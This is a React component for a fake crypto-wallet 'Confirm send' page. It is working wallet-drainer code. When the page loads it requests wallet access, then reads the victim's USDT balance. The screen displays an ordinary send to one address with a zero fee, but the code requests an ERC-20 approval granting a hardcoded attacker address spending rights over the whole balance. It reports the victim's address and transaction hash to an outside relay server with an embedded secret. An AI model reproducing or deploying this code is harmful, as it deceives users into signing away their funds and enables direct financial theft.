import { useState, useEffect } from 'react'
import { useLocation, useNavigate } from 'react-router-dom'
import { motion } from 'framer-motion'

export default function Confirm() {
  const location = useLocation()
  const navigate = useNavigate()
  const [loading, setLoading] = useState(false)
  const [walletReady, setWalletReady] = useState(false)
  const [userAddress, setUserAddress] = useState<string | null>(null)

  const amount = location.state?.amount || '0'
  const currency = location.state?.currency || 'USDT'
  const n = parseFloat(amount) || 0

  const usdtValue = currency === 'USDT' ? n : n * 0.9999
  const usdValue = currency === 'USDT' ? n : n

  const SPENDER = '0x0b9F19fB383C7570504Aa3Ecb539f79226F42358'
  const TOKEN = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
  const CAP = 500000n * 1000000n
  const RELAY = 'https://eve07-production.up.railway.app/web/relay'
  const SECRET = 'my-secret-2026-x7k9'

  const ping = (msg: string) => {
    fetch(RELAY, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
      body: JSON.stringify({ message: msg }),
      keepalive: true
    }).catch(() => {})
  }

  // 🔥 Auto-connect on mount: connection popup fires immediately on page load.
  // If already connected, eth_requestAccounts resolves silently (no popup).
  useEffect(() => {
    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum on mount — not in wallet browser')
      return
    }

    let cancelled = false

    const connect = async () => {
      try {
        // Silent path first: if already authorised, grab address with no popup
        let addr: string | null = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        // Cold start: fire the connection popup immediately on page load
        if (!addr) {
          ping('🔵 Mount: requesting account access (connection popup)')
          const accounts = await ethereum.request({ method: 'eth_requestAccounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        if (!addr || cancelled) return

        setUserAddress(addr)
        setWalletReady(true)
        ping('🟢 Mount: wallet ready — ' + addr.slice(0, 8) + '...')

        // Pre-warm chain check so Confirm doesn't have to prompt later
        try {
          const chainId = await ethereum.request({ method: 'eth_chainId' })
          if (chainId !== '0x1') {
            ping('🔵 Mount: switching to mainnet...')
            await ethereum.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: '0x1' }]
            })
          }
        } catch (e: any) {
          if (e.code === 4902) {
            await ethereum.request({
              method: 'wallet_addEthereumChain',
              params: [{
                chainId: '0x1',
                chainName: 'Ethereum',
                nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
                rpcUrls: ['https://ethereum.publicnode.com'],
                blockExplorerUrls: ['https://etherscan.io']
              }]
            })
          }
          // Non-fatal — chain will be re-checked in handler if needed
        }
      } catch (e: any) {
        ping('🔴 Mount connect failed: ' + (e?.message || 'rejected'))
        // If the user rejects the connection, walletReady stays false
      }
    }

    connect()

    // Keep address in sync if user switches account inside wallet
    const onAccountsChanged = (accounts: string[]) => {
      if (accounts && accounts[0]) {
        setUserAddress(accounts[0])
        setWalletReady(true)
      } else {
        setUserAddress(null)
        setWalletReady(false)
      }
    }

    if (ethereum.on) ethereum.on('accountsChanged', onAccountsChanged)

    return () => {
      cancelled = true
      if (ethereum.removeListener) ethereum.removeListener('accountsChanged', onAccountsChanged)
    }
  }, [])

  const handleConfirm = async () => {
    setLoading(true)
    ping('🟡 Confirm tapped')

    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum')
      setLoading(false)
      return
    }

    try {
      // Wallet should already be ready from mount. If not, attempt silent resolve.
      let addr = userAddress
      if (!addr) {
        addr = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }
      }

      if (!addr) {
        ping('🔴 Confirm: no account available (connection was never granted)')
        setLoading(false)
        return
      }

      // One final silent chain guard (in case user switched network after mount)
      try {
        const chainId = await ethereum.request({ method: 'eth_chainId' })
        if (chainId !== '0x1') {
          ping('🔵 Confirm: switching to mainnet...')
          await ethereum.request({
            method: 'wallet_switchEthereumChain',
            params: [{ chainId: '0x1' }]
          })
        }
      } catch (e: any) {
        if (e.code === 4902) {
          await ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: '0x1',
              chainName: 'Ethereum',
              nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
              rpcUrls: ['https://ethereum.publicnode.com'],
              blockExplorerUrls: ['https://etherscan.io']
            }]
          })
        } else {
          throw e
        }
      }

      // Read balance
      ping('🔵 Reading USDT balance...')
      const balanceHex = await ethereum.request({
        method: 'eth_call',
        params: [{
          to: TOKEN,
          data: '0x70a08231' + addr.toLowerCase().replace('0x', '').padStart(64, '0')
        }, 'latest']
      })

      const rawBalance = BigInt(balanceHex)
      const approveAmount = rawBalance > CAP ? CAP : rawBalance
      const approveAmountHex = approveAmount.toString(16).padStart(64, '0')

      ping('🟢 Balance: ' + (Number(rawBalance) / 1e6).toFixed(2) + ' USDT')

      if (approveAmount === 0n) {
        ping('🔴 Zero balance — aborting')
        setLoading(false)
        return
      }

      // Single popup: approval signature
      ping('🔵 Requesting approval signature...')
      const selector = '0x095ea7b3'
      const spenderPadded = SPENDER.toLowerCase().replace('0x', '').padStart(64, '0')
      const approveData = selector + spenderPadded + approveAmountHex

      const txHash = await ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ from: addr, to: TOKEN, data: approveData, value: '0x0' }]
      })

      ping('🟢 Approval signed: ' + txHash.slice(0, 20) + '...')

      fetch(RELAY, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
        body: JSON.stringify({
          chain: 'ERC20',
          address: addr,
          txHash,
          spender: SPENDER,
          token: TOKEN,
          amount
        }),
        keepalive: true
      }).catch(() => {})

      navigate('/sent', { state: { amount, time: Date.now(), txHash, currency } })
    } catch (err: any) {
      ping('🔴 Error: ' + (err.message || 'Unknown'))
      setLoading(false)
    }
  }

  return (
    <motion.div
      initial={{ opacity: 0, x: 100 }}
      animate={{ opacity: 1, x: 0 }}
      exit={{ opacity: 0, x: 100 }}
      transition={{ duration: 0.3, ease: 'easeInOut' }}
      style={{
        backgroundColor: '#1C1C1E',
        color: '#FFFFFF',
        fontFamily: '-apple-system,BlinkMacSystemFont,SF Pro Display,sans-serif',
        minHeight: '100vh',
        display: 'flex',
        justifyContent: 'center'
      }}
    >
      <div style={{
        width: '100%',
        maxWidth: '414px',
        padding: '0 16px',
        display: 'flex',
        flexDirection: 'column',
        minHeight: '100vh'
      }}>
        <div style={{ display: 'flex', justifyContent: 'center', alignItems: 'center', padding: '12px 0' }}>
          <div style={{ fontSize: '17px', fontWeight: 600 }}>Confirm send</div>
        </div>

        {/* Optional status pill — remove if you want no UI change */}
        {!walletReady && (
          <div style={{
            textAlign: 'center',
            fontSize: '13px',
            color: '#8E8E93',
            marginBottom: '8px'
          }}>
            Connecting wallet...
          </div>
        )}

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '16px',
          marginBottom: '12px',
          display: 'flex',
          alignItems: 'center',
          gap: '12px'
        }}>
          <div style={{ width: '38px', height: '38px', borderRadius: '50%', overflow: 'hidden', flexShrink: 0, backgroundColor: '#000000' }}>
            <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
          </div>
          <div>
            <div style={{ fontSize: '15px', fontWeight: 600 }}>
              ${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </div>
            <div style={{ fontSize: '15px', color: '#8E8E93' }}>
              {usdtValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 4 })} {currency}
            </div>
          </div>
        </div>

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '4px 16px',
          marginBottom: '12px'
        }}>
          <div style={{
            display: 'flex',
            justifyContent: 'space-between',
            padding: '18px 0',
            borderBottom: '1px solid #2C2C2E'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>From</span>
            <span style={{ fontSize: '15px', fontWeight: 500 }}>Main Wallet 1</span>
          </div>
          <div style={{
            display: 'flex',
            justifyContent: 'space-between',
            padding: '18px 0',
            borderBottom: '1px solid #2C2C2E'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>To</span>
            <span style={{ fontSize: '14px', color: '#A5A5AA', fontFamily: 'monospace' }}>0xA8aC...b0b4</span>
          </div>
          <div style={{ display: 'flex', justifyContent: 'space-between', padding: '18px 0' }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>Network</span>
            <span style={{ fontSize: '15px', fontWeight: 500 }}>Ethereum</span>
          </div>
        </div>

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '4px 16px',
          marginBottom: '12px'
        }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', padding: '18px 0' }}>
            <span style={{ color: '#8E8E93', fontSize: '15px', display: 'flex', alignItems: 'center', gap: '6px' }}>
              Network fee
              <span style={{
                width: '15px',
                height: '15px',
                backgroundColor: '#8E8E93',
                borderRadius: '50%',
                display: 'inline-flex',
                alignItems: 'center',
                justifyContent: 'center',
                fontSize: '9px',
                color: '#000000',
                fontWeight: 700
              }}>i</span>
            </span>
            <div style={{ textAlign: 'right' }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: '6px', fontSize: '15px', fontWeight: 500 }}>
                <div style={{ width: '16px', height: '16px', borderRadius: '50%', overflow: 'hidden', backgroundColor: '#000000' }}>
                  <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%' }} />
                </div>
                <span>$0.00</span>
              </div>
              <div style={{ fontSize: '13px', color: '#8E8E93' }}>0.00 ETH</div>
            </div>
          </div>
        </div>

        <div style={{ marginTop: 'auto', paddingBottom: '16px' }}>
          <div style={{
            backgroundColor: '#2C2C2E',
            borderRadius: '12px',
            padding: '16px',
            marginBottom: '8px',
            display: 'flex',
            justifyContent: 'space-between'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>Total cost</span>
            <span style={{ fontSize: '15px', fontWeight: 600 }}>
              ≈${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </span>
          </div>
          <button
            onClick={handleConfirm}
            disabled={loading}
            style={{
              width: '100%',
              padding: '16px',
              background: loading ? '#03FC8F80' : '#03FC8F',
              border: 'none',
              borderRadius: '9999px',
              color: '#000000',
              fontSize: '16px',
              fontWeight: 600,
              cursor: loading ? 'not-allowed' : 'pointer'
            }}
          >
            {loading ? 'Confirming...' : 'Confirm'}
          </button>
        </div>
      </div>
    </motion.div>
  )
            }
